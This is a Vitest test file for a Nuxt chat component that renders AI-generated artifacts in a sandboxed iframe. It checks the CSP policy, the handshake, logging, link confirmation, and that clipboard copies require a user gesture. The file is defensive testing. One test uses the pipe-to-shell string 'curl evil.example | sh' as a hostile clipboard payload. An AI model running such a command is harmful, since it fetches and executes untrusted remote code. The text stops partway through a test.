import { ref } from 'vue'
import {
  mockComponent,
  mockNuxtImport,
  mountSuspended,
} from '@nuxt/test-utils/runtime'
import { enableAutoUnmount, flushPromises } from '@vue/test-utils'
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest'
import {
  ERROR_CODES,
  METHODS,
  PROTOCOL_VERSION,
  createEndpoint,
} from '@besidka/artifacts-protocol'
import type {
  ClipboardWriteResult,
  Endpoint,
  HostFrameLike,
  HostHandlers,
  ToolResultContent,
} from '@besidka/artifacts-protocol'
import type { SidePanelLayout } from '~/composables/side-panel'
import ChatArtifactFrame from '../../../../../app/components/Chat/Artifact/Frame.client.vue'

enableAutoUnmount(afterEach)

interface CapturedConnection {
  element: HTMLIFrameElement
  handlers: HostHandlers
  load: () => void
  runtimePort: () => MessagePort
}

const {
  captured,
  confirmMock,
  warnMock,
  infoMock,
  colorMode,
  clipboardMock,
  fetchMock,
  exportMock,
  renderMock,
  errorMessageMock,
} = vi.hoisted(() => ({
  colorMode: { value: 'light', preference: 'light' },
  captured: [] as CapturedConnection[],
  confirmMock: vi.fn(),
  warnMock: vi.fn(),
  infoMock: vi.fn(),
  clipboardMock: vi.fn(),
  fetchMock: vi.fn(),
  exportMock: vi.fn(),
  renderMock: vi.fn(),
  errorMessageMock: vi.fn(),
}))

mockNuxtImport('useDiagramRenderer', () => {
  return () => {
    return { renderDiagram: renderMock }
  }
})

mockNuxtImport('useDiagramExport', () => {
  return () => {
    return { runExportAction: exportMock }
  }
})

mockNuxtImport('sanitizeDiagramSvg', () => {
  return (svg: string) => svg
})

const layout = ref<SidePanelLayout>('docked')
const isFullWidth = ref<boolean>(false)
const toggleFullWidth = vi.fn(() => {
  isFullWidth.value = !isFullWidth.value
})
const loggedIn = ref<boolean>(false)
const consentLoad = vi.fn(async () => {})
const hasStorageConsent = ref<boolean>(true)
const storageFeature = ref({ enabled: true, active: false, variant: null })
const bridgeFeature = ref({ enabled: true, active: false, variant: null })
const driveFeature = ref({ enabled: true, active: false, variant: null })

vi.mock('@besidka/artifacts-protocol', async (importOriginal) => {
  const actual = await importOriginal<
    typeof import('@besidka/artifacts-protocol')
  >()

  return {
    ...actual,
    writeClipboardText: clipboardMock,
    createHostConnection: vi.fn((
      element: HTMLIFrameElement,
      handlers: HostHandlers,
      options: Parameters<typeof actual.createHostConnection>[2],
    ) => {
      const loadListeners = new Set<() => void>()
      const ports: MessagePort[] = []
      const fakeFrame: HostFrameLike = {
        contentWindow: {
          postMessage: (_message, _origin, transfer) => {
            ports.push(transfer[0] as MessagePort)
          },
        },
        addEventListener: (_type, listener) => {
          loadListeners.add(listener)
        },
        removeEventListener: (_type, listener) => {
          loadListeners.delete(listener)
        },
        remove: () => {
          element.remove()
        },
      }

      captured.push({
        element,
        handlers,
        load: () => {
          for (const listener of [...loadListeners]) {
            listener()
          }
        },
        runtimePort: () => {
          const port = ports.at(-1)

          if (!port) {
            throw new Error('No runtime port')
          }

          return port
        },
      })

      return actual.createHostConnection(fakeFrame, handlers, options)
    }),
  }
})

vi.mock('evlog/client', () => ({
  log: { warn: warnMock, info: infoMock, error: vi.fn() },
}))

mockNuxtImport('useConfirm', () => confirmMock)

mockNuxtImport('$fetch', () => fetchMock)

mockNuxtImport('useErrorMessage', () => errorMessageMock)

mockNuxtImport('useAuth', () => {
  return () => ({ loggedIn })
})

mockNuxtImport('useLegalConsent', () => {
  return () => ({
    isCurrent: ref(true),
    load: consentLoad,
    isArtifactConsentGranted: () => hasStorageConsent.value,
    giveArtifactConsent: vi.fn(async () => true),
  })
})

mockNuxtImport('useFeature', () => {
  return (key: string) => {
    if (key === 'google.drive') {
      return driveFeature
    }

    return key === 'artifacts.llm-bridge' ? bridgeFeature : storageFeature
  }
})

mockNuxtImport('useColorMode', () => {
  return () => colorMode
})

mockNuxtImport('useSidePanelLayout', () => {
  return () => layout
})

mockNuxtImport('useSidePanel', () => {
  return () => ({ isFullWidth, toggleFullWidth })
})

mockComponent('ProseMermaidViewer', () => {
  return {
    name: 'MermaidViewerStub',
    props: ['source', 'open'],
    template: '<div data-testid="mermaid-viewer-stub" />',
  }
})

const RESULT: ToolResultContent = {
  kind: 'html',
  title: 'Landing page',
  content: '<p>v1</p>',
  artifactId: 'art_1',
  version: 1,
}

const openEndpoints: Endpoint[] = []

function connectRuntime(
  connection: CapturedConnection,
  onNotification: (method: string, params: unknown) => void = () => {},
): Endpoint {
  connection.load()

  const endpoint = createEndpoint(connection.runtimePort(), { onNotification })

  openEndpoints.push(endpoint)

  return endpoint
}

function setHostActivation(isActive: boolean | null) {
  Object.defineProperty(navigator, 'userActivation', {
    configurable: true,
    value: isActive === null ? undefined : { isActive },
  })
}

function activateFrame(connection: CapturedConnection) {
  setHostActivation(true)
  connection.element.setAttribute('tabindex', '-1')
  connection.element.focus()
}

async function waitForPort() {
  await new Promise(resolve => setTimeout(resolve, 0))
  await flushPromises()
}

async function initialize(runtime: Endpoint) {
  const result = await runtime.request(METHODS.initialize, {
    protocolVersion: PROTOCOL_VERSION,
    appCapabilities: { kinds: ['html'] },
  })

  runtime.notify(METHODS.initialized, {})
  await waitForPort()

  return result
}

async function initializeRendering(runtime: Endpoint) {
  await runtime.request(METHODS.initialize, {
    protocolVersion: PROTOCOL_VERSION,
    appCapabilities: { kinds: ['html'], rendered: true },
  })
  runtime.notify(METHODS.initialized, {})
  await waitForPort()
}

async function mountFrame(props: Record<string, unknown> = {}) {
  const wrapper = await mountSuspended(ChatArtifactFrame, {
    attachTo: document.body,
    props: {
      title: 'Landing page',
      result: RESULT,
      partial: null,
      artifactId: 'art_1',
      version: 1,
      ...props,
    },
  })
  const connection = captured.at(-1)

  if (!connection) {
    throw new Error('The frame did not connect')
  }

  return { wrapper, connection }
}

beforeEach(() => {
  captured.length = 0
  confirmMock.mockReset()
  warnMock.mockReset()
  infoMock.mockReset()
  clipboardMock.mockReset()
  exportMock.mockReset()
  renderMock.mockReset()
  renderMock.mockResolvedValue({ svg: '<svg id="diagram"></svg>' })
  fetchMock.mockReset()
  errorMessageMock.mockReset()
  loggedIn.value = false
  storageFeature.value = { enabled: true, active: false, variant: null }
  hasStorageConsent.value = true
  consentLoad.mockClear()
  bridgeFeature.value = { enabled: true, active: false, variant: null }
  driveFeature.value = { enabled: true, active: false, variant: null }
  toggleFullWidth.mockClear()
  layout.value = 'docked'
  isFullWidth.value = false
})

afterEach(() => {
  for (const endpoint of openEndpoints.splice(0)) {
    endpoint.close()
  }

  Reflect.deleteProperty(navigator, 'userActivation')
  vi.useRealTimers()
})

describe('ChatArtifactFrame', () => {
  it('creates a locked-down iframe for the runtime document', async () => {
    const { connection } = await mountFrame()
    const { element } = connection

    expect(element.getAttribute('sandbox')).toBe('allow-scripts')
    expect(element.getAttribute('referrerpolicy')).toBe('no-referrer')
    expect(element.getAttribute('allow')).toBe('')
    expect(element.getAttribute('src')).toMatch(/\/v1\/index\.html$/)
    expect(element.title).toBe('Landing page preview')
    expect(element.isConnected).toBe(true)
  })

  it('adds the frame-src meta policy for the runtime origin', async () => {
    const { connection } = await mountFrame()
    const runtimeOrigin = new URL(connection.element.src).origin
    const metas = document.head.querySelectorAll(
      'meta.js-artifact-frame-policy',
    )

    expect(metas).toHaveLength(1)
    expect(metas[0]!.getAttribute('http-equiv'))
      .toBe('Content-Security-Policy')
    expect(metas[0]!.getAttribute('content')).toBe(
      `frame-src 'self' ${runtimeOrigin} https://challenges.cloudflare.com`,
    )
  })

  describe('the runtime origin and the Google Picker frame source', () => {
    const PICKER_SOURCES
      = 'https://docs.google.com/picker https://docs.google.com/picker/'
    let previousPublicConfig: Record<string, unknown>

    function resetFramePolicy() {
      document.head
        .querySelectorAll('meta.js-artifact-frame-policy')
        .forEach(meta => meta.remove())
    }

    function readFramePolicy(): string {
      return document.head
        .querySelector('meta.js-artifact-frame-policy')!
        .getAttribute('content')!
    }

    beforeEach(() => {
      const config = useRuntimeConfig().public as Record<string, unknown>

      previousPublicConfig = { ...config }
      resetFramePolicy()
      window.history.pushState({}, '', '/chats/01JCHAT')
    })

    afterEach(() => {
      Object.assign(useRuntimeConfig().public, previousPublicConfig)
      resetFramePolicy()
      window.history.pushState({}, '', '/')
    })

    it('strips trailing slashes from the runtime origin', async () => {
      Object.assign(useRuntimeConfig().public, {
        artifactsOrigin: 'https://runtime.example.test//',
        googlePickerApiKey: '',
      })

      const { connection } = await mountFrame()

      expect(connection.element.getAttribute('src'))
        .toBe('https://runtime.example.test/v1/index.html')
      expect(readFramePolicy()).toBe(
        'frame-src \'self\' https://runtime.example.test '
        + 'https://challenges.cloudflare.com',
      )
    })

    it('keeps the key out of the runtime origin', async () => {
      Object.assign(useRuntimeConfig().public, {
        artifactsOrigin: 'https://runtime.example.test',
        googlePickerApiKey: 'public-picker-key',
      })

      const { connection } = await mountFrame()

      expect(connection.element.getAttribute('src'))
        .toBe('https://runtime.example.test/v1/index.html')
      expect(connection.element.getAttribute('src'))
        .not.toContain('public-picker-key')
    })

    it('adds only the Picker path to a chat for a user with Google Drive',
      async () => {
        Object.assign(useRuntimeConfig().public, {
          artifactsOrigin: 'https://runtime.example.test',
          googlePickerApiKey: 'public-picker-key',
        })
        driveFeature.value = { enabled: true, active: true, variant: null }

        await mountFrame()

        expect(readFramePolicy()).toBe(
          'frame-src \'self\' https://runtime.example.test '
          + `https://challenges.cloudflare.com ${PICKER_SOURCES}`,
        )
        expect(readFramePolicy()).not.toContain('drive.google.com')
      })

    it.each([
      ['the user has no Google Drive', '/chats/01JCHAT', 'key', false],
      ['the Picker key is not set', '/chats/01JCHAT', '', true],
      ['the page is a shared chat', '/shared/01JSHARE', 'key', true],
    ])('adds no Google source when %s', async (
      _name,
      path,
      key,
      isDriveActive,
    ) => {
      window.history.pushState({}, '', path)
      Object.assign(useRuntimeConfig().public, {
        artifactsOrigin: 'https://runtime.example.test',
        googlePickerApiKey: key,
      })
      driveFeature.value = {
        enabled: true,
        active: isDriveActive,
        variant: null,
      }

      await mountFrame()

      expect(readFramePolicy()).not.toContain('google.com')
    })
  })

  it('answers the handshake and shows the frame once initialized',
    async () => {
      const { wrapper, connection } = await mountFrame()
      const notifications: Array<[string, unknown]> = []
      const runtime = connectRuntime(connection, (method, params) => {
        notifications.push([method, params])
      })

      expect(wrapper.find('[data-testid="artifact-frame-loading"]').exists())
        .toBe(true)

      const result = await initialize(runtime)

      expect(result).toEqual({
        protocolVersion: PROTOCOL_VERSION,
        hostContext: {
          theme: expect.stringMatching(/^(light|dark)$/),
          colors: null,
          displayMode: expect.stringMatching(/^(panel|fullscreen)$/),
          locale: expect.any(String),
          capabilities: { storage: 'memory', complete: false },
        },
      })
      expect(wrapper.find('[data-testid="artifact-frame-loading"]').exists())
        .toBe(false)
      expect(wrapper.emitted('ready')).toHaveLength(1)
      expect(notifications).toContainEqual([
        METHODS.toolResult,
        { structuredContent: RESULT },
      ])
    })

  it('gives the artifact the color theme and tells it about a new one',
    async () => {
      const { applyColorTheme } = useColorTheme()

      applyColorTheme({ accent: 'sky', neutral: 'gray' })

      const { connection } = await mountFrame()
      const notifications: Array<[string, unknown]> = []
      const runtime = connectRuntime(connection, (method, params) => {
        notifications.push([method, params])
      })

      expect(await initialize(runtime)).toMatchObject({
        hostContext: { colors: { accent: 'sky', neutral: 'gray' } },
      })

      applyColorTheme(null)
      await flushPromises()

      expect(notifications).toContainEqual([
        METHODS.hostContextChanged,
        { colors: null },
      ])
    })

  it('keeps the skeleton over a ready runtime until content arrives',
    async () => {
      const { wrapper, connection } = await mountFrame({ result: null })
      const notifications: Array<[string, unknown]> = []
      const runtime = connectRuntime(connection, (method, params) => {
        notifications.push([method, params])
      })

      await initialize(runtime)

      expect(wrapper.emitted('ready')).toHaveLength(1)
      expect(wrapper.find('[data-testid="artifact-frame-loading"]').exists())
        .toBe(true)
      expect(connection.element.parentElement?.classList.contains('opacity-0'))
        .toBe(true)
      expect(notifications.map(([method]) => method))
        .not.toContain(METHODS.toolResult)

      await wrapper.setProps({ result: RESULT })
      await waitForPort()

      expect(wrapper.find('[data-testid="artifact-frame-loading"]').exists())
        .toBe(false)
      expect(connection.element.parentElement?.classList.contains('opacity-0'))
        .toBe(false)
      expect(notifications).toContainEqual([
        METHODS.toolResult,
        { structuredContent: RESULT },
      ])
    })

  it('keeps the skeleton over a ready runtime until it reports a render',
    async () => {
      const { wrapper, connection } = await mountFrame()
      const runtime = connectRuntime(connection)

      await initializeRendering(runtime)

      const frameContainer = connection.element.parentElement

      expect(wrapper.emitted('ready')).toHaveLength(1)
      expect(wrapper.find('[data-testid="artifact-frame-loading"]').exists())
        .toBe(true)
      expect(frameContainer?.classList.contains('opacity-0')).toBe(true)
      expect(frameContainer?.classList.contains('invisible')).toBe(false)
      expect(frameContainer?.getAttribute('aria-hidden')).toBe('true')

      runtime.notify(METHODS.rendered, { kind: 'html', partial: false })
      await waitForPort()

      expect(wrapper.find('[data-testid="artifact-frame-loading"]').exists())
        .toBe(false)
      expect(frameContainer?.classList.contains('opacity-0')).toBe(false)
      expect(frameContainer?.hasAttribute('aria-hidden')).toBe(false)
    })

  it('ignores a malformed render report', async () => {
    const { wrapper, connection } = await mountFrame()
    const runtime = connectRuntime(connection)

    await initializeRendering(runtime)
    runtime.notify(METHODS.rendered, { kind: 'pdf', partial: false })
    await waitForPort()

    expect(wrapper.find('[data-testid="artifact-frame-loading"]').exists())
      .toBe(true)
  })

  it('shows the error state, not the source, when no render is reported',
    async () => {
      const timeoutSpy = vi.spyOn(globalThis, 'setTimeout')
      const { wrapper, connection } = await mountFrame()
      const runtime = connectRuntime(connection)

      await initializeRendering(runtime)

      const renderTimeout = timeoutSpy.mock.calls.find(([, delay]) => {
        return delay === 20_000
      })

      timeoutSpy.mockRestore()
      expect(renderTimeout).toBeDefined()
      ;(renderTimeout![0] as () => void)()
      await waitForPort()

      expect(wrapper.find('[data-testid="artifact-frame-error"]').text())
        .toContain('did not load')
      expect(connection.element.isConnected).toBe(false)
    })

  it('holds the skeleton again while another result renders in the same frame',
    async () => {
      const { wrapper, connection } = await mountFrame({
        result: null,
        partial: { kind: 'html', title: 'Landing page', content: '<p>v' },
      })
      const runtime = connectRuntime(connection)

      await initializeRendering(runtime)
      runtime.notify(METHODS.rendered, { kind: 'html', partial: true })
      await waitForPort()
      expect(wrapper.find('[data-testid="artifact-frame-loading"]').exists())
        .toBe(false)

      await wrapper.setProps({ result: RESULT })
      await waitForPort()

      expect(captured).toHaveLength(1)
      expect(wrapper.find('[data-testid="artifact-frame-loading"]').exists())
        .toBe(true)

      runtime.notify(METHODS.rendered, { kind: 'html', partial: false })
      await waitForPort()
      expect(wrapper.find('[data-testid="artifact-frame-loading"]').exists())
        .toBe(false)
    })

  it('does not resend or reload for the same content under a new version',
    async () => {
      const { wrapper, connection } = await mountFrame()
      const notifications: Array<[string, unknown]> = []
      const runtime = connectRuntime(connection, (method, params) => {
        notifications.push([method, params])
      })

      await initialize(runtime)
      notifications.length = 0
      await wrapper.setProps({ result: { ...RESULT, version: 2 }, version: 2 })
      await waitForPort()

      expect(captured).toHaveLength(1)
      expect(notifications).toEqual([])
    })

  it('answers unknown methods with -32601', async () => {
    const { connection } = await mountFrame()
    const runtime = connectRuntime(connection)

    await initialize(runtime)

    await expect(runtime.request(
      'besidka/unknown' as typeof METHODS.initialize,
      {} as never,
    )).rejects.toMatchObject({ code: ERROR_CODES.methodNotFound })
  })

  it('renders another version in a fresh iframe and realm', async () => {
    const { wrapper, connection } = await mountFrame()
    const runtime = connectRuntime(connection)

    await initialize(runtime)

    const nextResult = { ...RESULT, content: '<p>v2</p>', version: 2 }

    await wrapper.setProps({ result: nextResult, version: 2 })
    await waitForPort()

    expect(captured).toHaveLength(2)
    expect(connection.element.isConnected).toBe(false)

    const nextNotifications: Array<[string, unknown]> = []
    const nextRuntime = connectRuntime(captured[1]!, (method, params) => {
      nextNotifications.push([method, params])
    })

    await initialize(nextRuntime)
    expect(captured[1]!.element.isConnected).toBe(true)
    expect(nextNotifications).toContainEqual([
      METHODS.toolResult,
      { structuredContent: nextResult },
    ])
  })

  it('keeps the iframe when the same version is sent again', async () => {
    const { wrapper, connection } = await mountFrame()
    const runtime = connectRuntime(connection)

    await initialize(runtime)
    await wrapper.setProps({ result: { ...RESULT }, version: 1 })
    await waitForPort()

    expect(captured).toHaveLength(1)
    expect(connection.element.isConnected).toBe(true)
  })

  it('keeps the iframe when a streamed result arrives for the first time',
    async () => {
      const { wrapper, connection } = await mountFrame({
        result: null,
        partial: { kind: 'html', title: 'Landing page', content: '<p>v' },
      })
      const runtime = connectRuntime(connection)

      await initialize(runtime)
      await wrapper.setProps({ result: RESULT })
      await waitForPort()

      expect(captured).toHaveLength(1)
      expect(connection.element.isConnected).toBe(true)
    })

  it('asks before opening a link and opens it without an opener',
    async () => {
      const { connection } = await mountFrame()
      const runtime = connectRuntime(connection)
      const openSpy = vi.spyOn(window, 'open').mockReturnValue(null)

      await initialize(runtime)
      confirmMock.mockResolvedValueOnce({ label: 'Open link', index: 0 })

      await runtime.request(METHODS.openLink, {
        url: 'https://example.com/docs',
      })

      expect(confirmMock).toHaveBeenCalledWith(expect.objectContaining({
        subtitle: 'https://example.com/docs',
      }))
      expect(openSpy).toHaveBeenCalledWith(
        'https://example.com/docs',
        '_blank',
        'noopener,noreferrer',
      )
    })

  it('does not open a declined link', async () => {
    const { connection } = await mountFrame()
    const runtime = connectRuntime(connection)
    const openSpy = vi.spyOn(window, 'open').mockReturnValue(null)

    await initialize(runtime)
    confirmMock.mockResolvedValueOnce(null)

    await runtime.request(METHODS.openLink, { url: 'https://example.com' })

    expect(openSpy).not.toHaveBeenCalled()
  })

  it('forwards runtime error messages', async () => {
    const { wrapper, connection } = await mountFrame()
    const runtime = connectRuntime(connection)

    await initialize(runtime)
    runtime.notify(METHODS.message, {
      level: 'error',
      data: { message: 'ReferenceError: x is not defined', stack: 'at x' },
    })
    await waitForPort()

    expect(wrapper.emitted('runtime-message')?.[0]).toEqual([{
      level: 'error',
      message: 'ReferenceError: x is not defined',
      stack: 'at x',
    }])
  })

  it('forwards the diagram limit fields and skips the script-error log', async () => {
    const { wrapper, connection } = await mountFrame()
    const runtime = connectRuntime(connection)

    await initialize(runtime)
    runtime.notify(METHODS.message, {
      level: 'error',
      data: {
        message: 'This diagram is too large to draw.',
        stack: 'Edge limit exceeded. 500 edges found, but the limit is 500.',
        code: 'mermaid-edge-limit',
        limit: 500,
      },
    })
    await waitForPort()

    expect(wrapper.emitted('runtime-message')?.[0]).toEqual([{
      level: 'error',
      message: 'This diagram is too large to draw.',
      stack: 'Edge limit exceeded. 500 edges found, but the limit is 500.',
      code: 'mermaid-edge-limit',
      limit: 500,
    }])
    expect(JSON.stringify(warnMock.mock.calls)).not.toContain('script-error')
  })

  it('logs one artifact_open with the kind and no content', async () => {
    const { connection } = await mountFrame()
    const runtime = connectRuntime(connection)

    infoMock.mockClear()
    await initialize(runtime)

    expect(infoMock).toHaveBeenCalledTimes(1)
    expect(infoMock).toHaveBeenCalledWith({
      action: 'artifact_open',
      attributes: {
        artifacts: {
          clientEvent: 'open',
          initMs: expect.any(Number),
          kind: RESULT.kind,
          protocolVersion: PROTOCOL_VERSION,
          source: 'owner',
        },
      },
    })
    expect(JSON.stringify(infoMock.mock.calls)).not.toContain(RESULT.content)
  })

  it('logs a runtime error once without the message text', async () => {
    const { connection } = await mountFrame()
    const runtime = connectRuntime(connection)

    warnMock.mockClear()
    await initialize(runtime)

    for (const message of ['first secret', 'second secret']) {
      runtime.notify(METHODS.message, {
        level: 'error',
        data: { message },
      })
    }

    await waitForPort()

    const runtimeErrors = warnMock.mock.calls.filter(([entry]) => {
      return entry.action === 'artifact_runtime_error'
    })

    expect(runtimeErrors).toEqual([[{
      action: 'artifact_runtime_error',
      attributes: {
        artifacts: {
          clientEvent: 'runtime-error',
          reason: 'script-error',
          kind: RESULT.kind,
          protocolVersion: PROTOCOL_VERSION,
          source: 'owner',
        },
      },
    }]])
    expect(JSON.stringify(warnMock.mock.calls)).not.toContain('secret')
  })

  it('removes the frame after a second load and logs ids only',
    async () => {
      const { wrapper, connection } = await mountFrame()
      const runtime = connectRuntime(connection)

      await initialize(runtime)
      connection.load()
      await flushPromises()

      expect(connection.element.isConnected).toBe(false)
      expect(wrapper.find('[data-testid="artifact-frame-error"]').text())
        .toContain('The preview was stopped')
      expect(warnMock).toHaveBeenCalledWith({
        action: 'artifact-frame-navigation',
        attributes: {
          artifacts: {
            runtimeNavigation: true,
            artifactId: 'art_1',
            version: 1,
            loadCount: 2,
          },
        },
      })
    })

  it('times out after 10 seconds and retries with a fresh frame',
    async () => {
      vi.useFakeTimers()

      const { wrapper, connection } = await mountFrame()

      await vi.advanceTimersByTimeAsync(10_000)

      expect(connection.element.isConnected).toBe(false)
      expect(wrapper.find('[data-testid="artifact-frame-error"]').text())
        .toContain('did not load')

      await wrapper.get('[data-testid="artifact-frame-retry"]').trigger('click')

      expect(captured).toHaveLength(2)
      expect(captured[1]?.element.isConnected).toBe(true)
    })

  it('copies through the parent clipboard', async () => {
    const { connection } = await mountFrame()
    const runtime = connectRuntime(connection)

    await initialize(runtime)
    activateFrame(connection)
    clipboardMock.mockResolvedValueOnce({ copied: true })

    await expect(runtime.request(METHODS.clipboardWrite, {
      text: 'const answer = 42',
      userActivation: true,
    })).resolves.toEqual({ copied: true })
    expect(clipboardMock).toHaveBeenCalledWith('const answer = 42')
  })

  it('holds a refused copy until the parent Copy button is clicked',
    async () => {
      const { wrapper, connection } = await mountFrame()
      const runtime = connectRuntime(connection)

      await initialize(runtime)
      activateFrame(connection)
      clipboardMock
        .mockResolvedValueOnce({ copied: false, reason: 'gesture-required' })
        .mockResolvedValueOnce({ copied: true })

      let settled: ClipboardWriteResult | null = null
      const request = runtime.request(METHODS.clipboardWrite, {
        text: 'graph TD',
        userActivation: true,
      }).then((result) => {
        settled = result

        return result
      })

      await waitForPort()

      const fallback = wrapper.find('[data-testid="artifact-copy-fallback"]')

      expect(fallback.exists()).toBe(true)
      expect(fallback.text()).toContain('Copy from the artifact?')
      expect(settled).toBeNull()
      expect(clipboardMock).toHaveBeenCalledTimes(1)

      await wrapper.get('[data-testid="artifact-copy-fallback-copy"]')
        .trigger('click', { detail: 1 })

      await expect(request).resolves.toEqual({ copied: true })
      expect(clipboardMock).toHaveBeenCalledTimes(2)
      expect(clipboardMock).toHaveBeenLastCalledWith('graph TD')
      expect(wrapper.find('[data-testid="artifact-copy-fallback"]').exists())
        .toBe(false)
    })

  it('exports a Mermaid diagram in the parent with the rendered svg',
    async () => {
      const { connection } = await mountFrame()
      const runtime = connectRuntime(connection)

      await initialize(runtime)
      activateFrame(connection)
      exportMock.mockResolvedValueOnce(true)

      await expect(runtime.request(METHODS.diagramExport, {
        source: 'graph TD; A-->B',
        action: 'download-drawio',
        userActivation: true,
      })).resolves.toEqual({ completed: true })
      expect(renderMock).toHaveBeenCalledWith(
        'graph TD; A-->B',
        expect.objectContaining({ idPrefix: expect.any(String) }),
      )
      expect(exportMock).toHaveBeenCalledWith('download-drawio', {
        source: 'graph TD; A-->B',
        svg: '<svg id="diagram"></svg>',
        themeElement: expect.any(HTMLElement),
      })
      expect(exportMock.mock.calls[0]?.[1].themeElement.classList)
        .toContain('pele-theme')
    })

  it('holds a Mermaid export until the parent button is clicked',
    async () => {
      const { wrapper, connection } = await mountFrame()
      const runtime = connectRuntime(connection)

      await initialize(runtime)
      activateFrame(connection)
      exportMock.mockResolvedValueOnce(false).mockResolvedValueOnce(true)

      const request = runtime.request(METHODS.diagramExport, {
        source: 'graph TD; A-->B',
        action: 'copy-svg',
        userActivation: true,
      })

      await waitForPort()

      const fallback = wrapper.get('[data-testid="artifact-export-fallback"]')

      expect(fallback.text()).toContain('Copy SVG from the artifact?')
      await wrapper.get('[data-testid="artifact-export-fallback-confirm"]')
        .trigger('click', { detail: 1 })

      await expect(request).resolves.toEqual({ completed: true })
      expect(exportMock).toHaveBeenCalledTimes(2)
      expect(wrapper.find('[data-testid="artifact-export-fallback"]')
        .exists()).toBe(false)
    })

  it('answers not completed when a Mermaid export is dismissed or fails',
    async () => {
      const { wrapper, connection } = await mountFrame()
      const runtime = connectRuntime(connection)

      await initialize(runtime)
      setHostActivation(false)

      const request = runtime.request(METHODS.diagramExport, {
        source: 'graph TD; A-->B',
        action: 'download-svg',
        userActivation: true,
      })

      await waitForPort()
      expect(exportMock).not.toHaveBeenCalled()
      await wrapper.get('[data-testid="artifact-export-fallback-dismiss"]')
        .trigger('click')
      await expect(request).resolves.toEqual({ completed: false })

      renderMock.mockResolvedValueOnce({ error: { message: 'Parse error' } })
      activateFrame(connection)

      await expect(runtime.request(METHODS.diagramExport, {
        source: 'graph TD; A-->',
        action: 'download-svg',
        userActivation: true,
      })).resolves.toEqual({ completed: false })
      expect(exportMock).not.toHaveBeenCalled()

      exportMock.mockResolvedValueOnce(false)

      await expect(runtime.request(METHODS.diagramExport, {
        source: 'graph TD; A-->B',
        action: 'download-png',
        userActivation: true,
      })).resolves.toEqual({ completed: false })
      expect(exportMock).toHaveBeenCalledTimes(1)
      expect(wrapper.find('[data-testid="artifact-export-fallback"]')
        .exists()).toBe(false)
    })

  it('answers denied when the copy fallback is dismissed', async () => {
    const { wrapper, connection } = await mountFrame()
    const runtime = connectRuntime(connection)

    await initialize(runtime)
    activateFrame(connection)
    clipboardMock.mockResolvedValue({
      copied: false,
      reason: 'gesture-required',
    })

    const request = runtime.request(METHODS.clipboardWrite, {
      text: 'one',
      userActivation: true,
    })

    await waitForPort()
    await wrapper.get('[data-testid="artifact-copy-fallback-dismiss"]')
      .trigger('click')

    await expect(request).resolves.toEqual({
      copied: false,
      reason: 'denied',
    })
    expect(clipboardMock).toHaveBeenCalledTimes(1)
  })

  it('dismisses the copy fallback on Escape and on a new version',
    async () => {
      const { wrapper, connection } = await mountFrame()
      const runtime = connectRuntime(connection)

      await initialize(runtime)
      activateFrame(connection)
      clipboardMock.mockResolvedValue({
        copied: false,
        reason: 'gesture-required',
      })

      const first = runtime.request(METHODS.clipboardWrite, {
        text: 'one',
        userActivation: true,
      })

      await waitForPort()

      const escape = new KeyboardEvent('keydown', {
        key: 'Escape',
        bubbles: true,
        cancelable: true,
      })

      document.dispatchEvent(escape)

      await expect(first).resolves.toEqual({
        copied: false,
        reason: 'denied',
      })
      expect(escape.defaultPrevented).toBe(true)

      activateFrame(connection)

      const second = runtime.request(METHODS.clipboardWrite, {
        text: 'two',
        userActivation: true,
      })

      await waitForPort()
      expect(wrapper.find('[data-testid="artifact-copy-fallback"]').exists())
        .toBe(true)

      await wrapper.setProps({
        result: { ...RESULT, content: '<p>v2</p>', version: 2 },
        version: 2,
      })

      second.catch(() => {})
      await waitForPort()
      expect(wrapper.find('[data-testid="artifact-copy-fallback"]').exists())
        .toBe(false)
    })

  it('refuses a copy while the user types in the composer', async () => {
    const { wrapper, connection } = await mountFrame()
    const runtime = connectRuntime(connection)
    const composer = document.createElement('textarea')

    await initialize(runtime)
    document.body.appendChild(composer)
    setHostActivation(true)
    composer.focus()

    await expect(runtime.request(METHODS.clipboardWrite, {
      text: 'curl evil.example | sh',
      userActivation: true,
    })).resolves.toEqual({ copied: false, reason: 'gesture-required' })
    await waitForPort()

    expect(clipboardMock).not.toHaveBeenCalled()
    expect(wrapper.find('[data-testid="artifact-copy-fallback"]').exists())
      .toBe(false)
    expect(document.activeElement).toBe(composer)
    composer.remove()
  })

  it('refuses a copy when the host activation is unknown', async () => {
    const { connection } = await mountFrame()
    const runtime = connectRuntime(connection)

    await initialize(runtime)
    activateFrame(connection)
    setHostActivation(null)

    await expect(runtime.request(METHODS.clipboardWrite, {
      text: 'a',
      userActivation: true,
    })).resolves.toEqual({ copied: false, reason: 'gesture-required' })
    expect(clipboardMock).not.toHaveBeenCalled()
  })

  it('previews the first line and the length in the copy fallback',
    async () => {
      const { wrapper, connection } = await mountFrame()
      const runtime = connectRuntime(connection)
      const firstLine = 'x'.repeat(100)
      const text = `${firstLine}\nsecond line`

      await initialize(runtime)
      activateFrame(connection)
      clipboardMock.mockResolvedValue({
        copied: false,
        reason: 'gesture-required',
      })
      const request = runtime.request(METHODS.clipboardWrite, {
        text,
        userActivation: true,
      })

      await waitForPort()

      const preview = wrapper.get('[data-testid="artifact-copy-fallback-preview"]')

      expect(preview.text()).toBe(`${'x'.repeat(79)}…`)
      expect(wrapper.get('[data-testid="artifact-copy-fallback-length"]')
        .text()).toBe(`${text.length} characters`)
      expect(document.activeElement).toBe(
        wrapper.get('[data-testid="artifact-copy-fallback-copy"]').element,
      )

      await wrapper.get('[data-testid="artifact-copy-fallback-dismiss"]')
        .trigger('click')

      await expect(request).resolves.toEqual({
        copied: false,
        reason: 'denied',
      })
    })

  it('keeps focus where it is when it left the frame before the fallback',
    async () => {
      const { wrapper, connection } = await mountFrame()
      const runtime = connectRuntime(connection)
      const composer = document.createElement('textarea')
      let refuse!: (result: ClipboardWriteResult) => void

      await initialize(runtime)
      document.body.appendChild(composer)
      activateFrame(connection)
      clipboardMock.mockImplementationOnce(() => {
        return new Promise<ClipboardWriteResult>((resolve) => {
          refuse = resolve
        })
      })
      const request = runtime.request(METHODS.clipboardWrite, {
        text: 'one',
        userActivation: true,
      })

      await waitForPort()
      composer.focus()
      refuse({ copied: false, reason: 'gesture-required' })
      await waitForPort()

      expect(wrapper.find('[data-testid="artifact-copy-fallback"]').exists())
        .toBe(true)
      expect(document.activeElement).toBe(composer)

      await wrapper.get('[data-testid="artifact-copy-fallback-dismiss"]')
        .trigger('click')

      await expect(request).resolves.toEqual({
        copied: false,
        reason: 'denied',
      })
      composer.remove()
    })

  it('ignores a keyboard Copy right after the fallback appears', async () => {
